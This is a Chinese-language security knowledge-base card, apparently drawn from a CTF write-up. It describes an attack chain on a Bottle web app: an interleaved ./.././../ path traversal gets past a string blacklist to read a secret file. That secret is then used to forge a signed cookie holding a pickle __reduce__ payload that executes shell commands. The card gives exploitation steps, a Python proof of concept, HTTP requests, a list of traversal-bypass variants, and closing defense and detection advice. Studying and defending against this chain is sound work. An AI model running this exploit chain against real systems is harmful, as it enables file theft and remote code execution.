---
id: web-python-bottle-download-interleaved-dotdot-traversal-secret-pickle-cookie-rce
title: Bottle 下载接口只拦连续 ../../ 与 ../ 前缀：./.././../ 交错穿越读 secret.txt，再伪造签名 Cookie 触发 pickle 反序列化 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: interleaved-dotdot-traversal-secret-signed-cookie-pickle-rce
tags:
- python
- bottle
- path-traversal
- waf-bypass
- signed-cookie
- pickle
- deserialization
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1024
  verified_at: '2026-12-10T04:00:46+08:00'
  notes: 已对照原文源码与截图核对：download 路由过滤 ../../ 连续段、/ 与 ../ 前缀、反斜杠，open(name) 直读；图19 filename=./../ 交错穿越返回 secret 内容 Hell0_H@cker_Y0u_A3r_Sm@r7；图20 __reduce__ 返回 exec + os.system cat /f* >> 1.txt，session 为 {name:[test()]}，response.set_cookie(name, session, secret=secret)；图21 GET /secret 携带伪造签名 Cookie 返回 200；图22 /download?filename=./1.txt 取回 flag 实测成功。与既有 Bottle 签名 Cookie 卡及通用交错穿越卡为 related 组合链、非同一链，保留。原文未给受影响版本；未本机复跑。
url: /docs/web/python/deserialization/web-python-bottle-download-interleaved-dotdot-traversal-secret-pickle-cookie-rce/
draft: false
kb_aliases:
- ./../ 交错目录穿越
- 下载接口 WAF 绕过
- secret.txt 读取
- Bottle 签名 Cookie 伪造
- get_cookie pickle __reduce__
---

## 一句话结论

Bottle 应用的 `/download` 接口只拦截连续 `'../../'`、以 `/` 或 `'../'` 开头的路径以及反斜杠，直接 `open(name)` 读取；用 `./.././../secret.txt` 这种交错写法即可绕过长黑名单（字符串里没有连续 `../../`、也不以 `../` 开头），读走 `secret.txt`。拿到 secret 后，用 `response.set_cookie(..., secret=secret)` 自行签发一个含 `__reduce__` 的 Cookie 发给 `/secret`：`request.get_cookie(name, secret=secret)` 验签通过后执行 Pickle 反序列化，命令结果可写文件再经 `/download` 取回，getshell。

## 原理

- **下载路由与字符串黑名单**：`name = request.query.filename`；`if '../../' in name or name.startswith('/') or name.startswith('../') or '\\' in name: 403`；随后 `open(name, 'rb')`。检查只针对**连续字面量**与**前缀**，没有 `os.path.realpath`/`commonpath` 归一化。
- **交错穿越**：`./.././../secret.txt` 归一化后等价于 `../../secret.txt`，但原字符串中 `../` 之间隔着 `./`，不含连续 `../../`；开头是 `./` 而不是 `../`；无绝对路径与反斜杠，四项检查全部通过。`open()` 按操作系统路径语义解析 `..`，成功读取应用上级目录的 `secret.txt`（原文实测返回 secret 内容 `Hell0_H@cker_Y0u_A3r_Sm@r7`）。
- **secret 即信任边界**：`/secret` 使用 `request.get_cookie("name", secret=secret)`；Bottle 的签名 Cookie 在验签通过后会对其内容做 Pickle 反序列化。secret 已泄露，攻击者拥有与服务端相同的签名能力。
- **Cookie 伪造**：定义带 `__reduce__` 的类返回 `(exec, ('import os; os.system(...)',))`；构造 `session = {'name': [test()]}`，用 `response.set_cookie("name", session, secret=secret)` 生成合法签名 Cookie，发给 `/secret` 触发 `pickle.loads` 执行命令（原文让命令把 flag 写到可下载目录 `1.txt`，再 `GET /download?filename=./1.txt` 取回）。
- **为什么成立**：两个漏洞串联——路径穿越提供 secret（绕过只匹配字面量的 WAF），签名 Cookie 的序列化把 secret 转化为代码执行；若任一处修复（realpath 校验或 JSON 序列化/白名单）链条即断。

## 触发条件

- 应用使用 Bottle，存在把用户 `filename` 直接 `open()` 的下载路由，且 WAF 只按连续 `../`/前缀/反斜杠做字符串检查。
- 同应用使用 `request.get_cookie(..., secret=...)` 且 Cookie 序列化器为 Pickle（Bottle 默认）。
- secret 文件可通过穿越读到（或 secret 以其它方式泄露）。
- 攻击者能向目标发送自定义 Cookie 并访问触发 `get_cookie` 的路由。

## 利用步骤

1. 审计源码确认下载路由的过滤规则与 Cookie 使用方式。
2. 用 `GET /download?filename=./.././../secret.txt` 读取 secret（层级按应用目录调整；可先读 `./../` 探路）。
3. 本地用同版本 Bottle 构造恶意 Cookie：
   ```python
   class test:
       def __reduce__(self):
           return (exec, ('import os; os.system("cat /f* >> 1.txt")',))
   session = {'name': [test()]}
   response.set_cookie("name", session, secret=secret)
   ```
4. 把生成的 Cookie 发给 `/secret` 触发反序列化；命令执行结果写到可读位置。
5. 通过 `GET /download?filename=./1.txt` 取回执行结果/flag。

## PoC

```http
GET /download?filename=./.././../secret.txt HTTP/1.1
Host: target
# 200，返回 secret 内容
```

```python
from bottle import response

class test:
    def __reduce__(self):
        return (exec, ('import os; os.system("cat /f* >> 1.txt")',))

session = {'name': [test()]}
response.set_cookie("name", session, secret="<上一步读到的 secret>")
print(response._cookies)
```

```http
GET /secret HTTP/1.1
Host: target
Cookie: name=<生成的签名 Cookie>

GET /download?filename=./1.txt HTTP/1.1
```

说明：原文截图验证了穿越读取、Cookie 生成、`/secret` 触发与 `./1.txt` 取回 flag；未在本机复跑。

## 变体与关联

- 签名 Cookie pickle 反序列化本身见 [[web-python-deserialization-bottle-signed-cookie-pickle-rce]]；本卡的增量是「用交错目录穿越拿到 secret」的完整入口链。
- 下载接口穿越与其他 WAF 关键字绕过见 [[web-generic-file-inclusion-flask-sendfile-download-traversal]]；交错变体还包括 `....//`、`..%2f`、`%2e%2e/`、`..././`、双写等，按目标检查规则选择。
- 若 Cookie 序列化器改为 JSON：只能伪造数据，不能 RCE；若下载路由使用 `send_from_directory`/realpath 校验：穿越失效。
- 边界：WAF 先做路径归一化再匹配、禁止 `..` 任意出现、secret 不在可穿越目录、或无 `get_cookie` pickle sink 时失败。

## 检测与防御

- **路径**：`base = os.path.realpath(root)`；`target = os.path.realpath(os.path.join(base, name))`；校验 `commonpath([base, target]) == base`；拒绝含 `..` 的任何形式（归一化后）。
- **Cookie**：不要依赖签名信任任意对象；使用 JSON 序列化器或 `RestrictedUnpickler` 白名单；secret 不落盘到可读取路径、定期轮换。
- **检测**：`filename` 中出现 `./../`、`....//`、`%2e` 等交错/编码穿越；同一 IP 先读 `secret.txt` 再向 `/secret` 发送异常 Cookie；Cookie 解码后出现 Pickle 魔术字节/`__reduce__`/`os.system`。
